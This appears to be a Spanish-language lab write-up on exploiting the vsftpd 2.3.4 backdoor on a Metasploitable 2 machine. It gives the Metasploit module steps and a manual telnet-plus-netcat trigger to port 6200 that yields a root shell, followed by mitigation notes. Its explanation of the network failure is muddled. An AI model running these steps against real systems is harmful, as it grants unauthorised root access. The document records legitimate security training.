# 002 — Puerto 21 / vsftpd 2.3.4 (backdoor)

**Fecha:** 26/12/2026
**Puerto / Servicio:** 21 (y 6200) · vsftpd 2.3.4
**Tipo:** Backdoor con ejecución de comandos como root

## Objetivo
Obtener acceso root en M2 explotando la versión vulnerable de vsftpd.

## Reconocimiento
`nmap -sV -p 21,6200 192.168.56.107` → identifica **vsftpd 2.3.4**, versión con una backdoor conocida que permite hacer root.

## La vulnerabilidad
vsftpd 2.3.4 trae una puerta trasera: el servicio vigila el nombre de usuario del login FTP y, si **termina en `:)`**, abre el puerto **6200** escuchando comandos como root. Ese tipo de conexión se llama *bind shell*: la víctima abre el puerto y espera a que el atacante se conecte a él.

## Explotación

### Intento con Metasploit (no funcionó en mi entorno)
1. Abrí la consola con `msfconsole` y confirmé el módulo con `search vsftpd`.
2. `use exploit/unix/ftp/vsftpd_234_backdoor`, luego `set RHOSTS` y `set RPORT` para elegir la máquina objetivo y su puerto.
3. Al correr `run`, la backdoor **se abría pero no se concretaba la sesión**. Además me pedía `LHOST`, cosa que en las guías de este laboratorio no les solicitan.
4. Diagnóstico: reinicié M2 y ejecuté `watch -n 1 'netstat -lnt | grep 6200'` para ver actividad en el puerto 6200, y **no sucedió nada**. Luego `nc -vz 192.168.56.107 6200` dio respuesta pero **sin conexión**.
5. Causa: un *bind shell* necesita que el atacante **reciba** datos del objetivo, pero en mi red WSL2 solo puede **enviar**, no recibir. Por eso el método tradicional no funciona aquí.

### Explotación manual (funcionó)
1. **Terminal 1:** `telnet 192.168.56.107 21`, con un USER y PASS genéricos pero el **USER terminando en `:)`** → dispara la backdoor. La sesión queda "colgada" sin avanzar.
2. **Terminal 2:** `nc 192.168.56.107 6200` → shell donde ya puedo leer y escribir.
3. `whoami` e `id` → confirman acceso completo: **root**.
4. Limpieza: `passwd msfadmin` para cambiar la contraseña genérica y `shutdown 1` para apagar M2.

## Evidencia
Imagen 1. Problema de conexión con `run exploit/unix/ftp/vsftpd_234_backdoor`:
<img width="733" height="631" alt="Problema de conexión con el módulo de Metasploit" src="https://github.com/user-attachments/assets/7f888cf6-25b2-4ea3-865b-63a2a8af0953" />

Imagen 2. Uso de `telnet` (disparo de la backdoor):
<img width="554" height="198" alt="Uso de telnet al puerto 21" src="https://github.com/user-attachments/assets/3113339a-ab65-4af1-89c6-26b29eb9b23d" />

Imagen 3. `whoami` → root:
<img width="535" height="110" alt="whoami confirmando acceso root" src="https://github.com/user-attachments/assets/a4504682-9947-439e-bec6-e866ca3eba38" />

Imagen 4. `shutdown` desde Ubuntu para apagar M2:
<img width="715" height="186" alt="shutdown de M2 desde la shell" src="https://github.com/user-attachments/assets/2c3b8d43-8583-4a20-8bce-ecfd3e79f410" />

Imagen 5. M2 apagándose:
<img width="729" height="410" alt="Metasploitable apagándose" src="https://github.com/user-attachments/assets/21fe9f2e-b33f-4f02-87e0-65c31cff1134" />

## Causa raíz
No es posible un *bind Shell* debido a que Ubuntu no permite una conexión de regreso

## Cómo se corrige / mitigación
- Mantener los servicios **actualizados**: vsftpd 2.3.4 es el ejemplo perfecto de una versión que nunca debería estar en producción.
- Segmentar la red y usar **firewall** para distinguir qué equipos pueden alcanzar cada puerto.

## Qué aprendí
La prueba y error fue lo que reveló la limitación de red (M2 no puede responder a mi Ubuntu), que impide el *bind shell* del método tradicional. Aun así, entendiendo el mecanismo de la backdoor, la explotación manual con `telnet` + `nc` logra el root.
